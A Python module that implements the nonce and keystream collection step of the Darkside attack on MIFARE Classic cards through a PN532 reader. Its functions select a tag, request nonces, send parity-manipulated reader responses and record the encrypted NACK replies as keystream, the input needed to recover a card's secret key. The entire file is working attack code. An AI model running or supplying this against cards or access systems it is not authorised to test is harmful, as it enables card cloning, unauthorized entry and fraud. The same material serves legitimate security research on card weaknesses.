"""Host-side Darkside nonce acquisition for MIFARE Classic over PN532."""

from __future__ import annotations

import time
from dataclasses import dataclass, field

from crapto1 import parity8, validate_prng_nonce
from pn532_enum import Command, Status
from pn532_mfoc import (
    _bytes_to_bitstream_with_parity,
    _ciu_transceive_bits,
    _config_normal_mode,
    _config_raw_mode,
    _extract_data_and_parity,
    _field_cycle,
    _select_passive_target,
)
from unit.calc import crc16A


def _reflect8(value: int) -> int:
    out = 0
    for bit in range(8):
        out = (out << 1) | ((value >> bit) & 1)
    return out


def _parity_bits_from_byte(value: int) -> list[int]:
    return [(value >> bit) & 1 for bit in range(8)]


@dataclass
class DarksideSample:
    uid: int
    nt: int
    nr: int
    ar: int
    par_list: list[int] = field(default_factory=lambda: [0] * 8)
    ks_list: list[int] = field(default_factory=lambda: [0] * 8)
    seen: list[bool] = field(default_factory=lambda: [False] * 8)
    par_low: int = 0
    next_par: int = 0

    @property
    def complete(self) -> bool:
        return all(self.seen)

    @property
    def count(self) -> int:
        return sum(1 for item in self.seen if item)

    def par_hex(self) -> str:
        return "".join(f"{value:02X}" for value in self.par_list)

    def ks_hex(self) -> str:
        return "".join(f"{value & 0x0F:02X}" for value in self.ks_list)


def _request_tag_nonce(dev, block: int, key_type: int) -> tuple[bytes, int] | None:
    cmd = bytes([key_type & 0xFF, block & 0xFF])
    frame = cmd + crc16A(cmd)
    tx_bits, tx_bitlen = _bytes_to_bitstream_with_parity(frame, [parity8(byte) for byte in frame])
    rx, rx_bitlen = _ciu_transceive_bits(dev, tx_bits, tx_bitlen, rx_timeout_ms=80)
    if rx is None or rx_bitlen < 32:
        return None
    rx_data, _ = _extract_data_and_parity(rx, rx_bitlen)
    if len(rx_data) < 4:
        return None
    return bytes(rx_data[:4]), int.from_bytes(rx_data[:4], "big")


def _send_reader_response_probe(
    dev,
    diff_index: int,
    parity_byte: int,
    nr_prefix: int = 0,
    ar: int = 0,
) -> tuple[int, int] | None:
    nr = (nr_prefix & 0xFFFFFF1F) | ((diff_index & 0x07) << 5)
    frame = nr.to_bytes(4, "big") + (ar & 0xFFFFFFFF).to_bytes(4, "big")
    tx_bits, tx_bitlen = _bytes_to_bitstream_with_parity(frame, _parity_bits_from_byte(parity_byte))
    rx, rx_bitlen = _ciu_transceive_bits(dev, tx_bits, tx_bitlen, rx_timeout_ms=80)
    if rx is None or rx_bitlen <= 0:
        return None
    rx_data, _ = _extract_data_and_parity(rx, rx_bitlen)
    if rx_data:
        return rx_data[0] & 0x0F, rx_bitlen
    return rx[0] & 0x0F, rx_bitlen


def acquire_darkside_sample(
    dev,
    block: int = 0,
    key_type: int = 0x60,
    max_attempts: int = 1200,
    field_off_ms: int = 6,
    field_settle_ms: int = 6,
    verbose: bool = False,
    progress_cb=None,
) -> tuple[DarksideSample | None, str | None]:
    groups: dict[int, DarksideSample] = {}
    uid_int: int | None = None
    try:
        _config_normal_mode(dev)
    except Exception:
        pass

    for attempt in range(1, max_attempts + 1):
        try:
            _config_normal_mode(dev)
        except Exception:
            pass
        if field_off_ms or field_settle_ms:
            _field_cycle(dev, off_ms=field_off_ms, settle_ms=field_settle_ms)
        uid = _select_passive_target(dev)
        if uid is None or len(uid) < 4:
            if progress_cb:
                progress_cb(attempt, max_attempts, None, "select failed")
            continue

        current_uid = int.from_bytes(uid[-4:], "big")
        if uid_int is None:
            uid_int = current_uid
        elif uid_int != current_uid:
            return None, "tag changed during darkside collection"

        _config_raw_mode(dev)
        nt_result = _request_tag_nonce(dev, block, key_type)
        if nt_result is None:
            if progress_cb:
                progress_cb(attempt, max_attempts, None, "no Nt")
            continue
        _, nt = nt_result

        if not validate_prng_nonce(nt):
            if progress_cb:
                progress_cb(attempt, max_attempts, None, f"hard Nt {nt:08X}")
            continue

        sample = groups.setdefault(nt, DarksideSample(uid=current_uid, nt=nt, nr=0, ar=0))
        diff_index = next((idx for idx, seen in enumerate(sample.seen) if not seen), 0)
        parity_byte = sample.next_par & 0xFF
        result = _send_reader_response_probe(dev, diff_index, parity_byte, nr_prefix=sample.nr, ar=sample.ar)
        found = result is not None
        if found:
            nack_enc, _ = result
            if diff_index == 0:
                sample.par_low = parity_byte & 0xE0
            sample.par_list[diff_index] = _reflect8(parity_byte)
            sample.ks_list[diff_index] = nack_enc ^ 0x05
            sample.seen[diff_index] = True
            sample.next_par = sample.par_low
            if verbose:
                print(
                    f"  try {attempt:04d}: Nt={nt:08X} diff={diff_index} "
                    f"nack={nack_enc:X} ks={sample.ks_list[diff_index]:X} "
                    f"par={sample.par_list[diff_index]:02X} ({sample.count}/8)"
                )
        else:
            if diff_index == 0 and sample.count == 0:
                sample.next_par = (parity_byte + 1) & 0xFF
            else:
                sample.next_par = ((parity_byte + 1) & 0x1F) | sample.par_low

        if sample.complete:
            try:
                _config_normal_mode(dev)
            except Exception:
                pass
            return sample, None

        if progress_cb:
            best = max((item.count for item in groups.values()), default=0)
            progress_cb(attempt, max_attempts, sample, "nack" if found else f"best {best}/8")

        time.sleep(0.002)

    try:
        _config_normal_mode(dev)
    except Exception:
        pass

    best_count = max((item.count for item in groups.values()), default=0)
    if uid_int is None:
        return None, "no tag selected"
    return None, f"could not collect a complete darkside sample (best {best_count}/8)"


__all__ = ["DarksideSample", "acquire_darkside_sample"]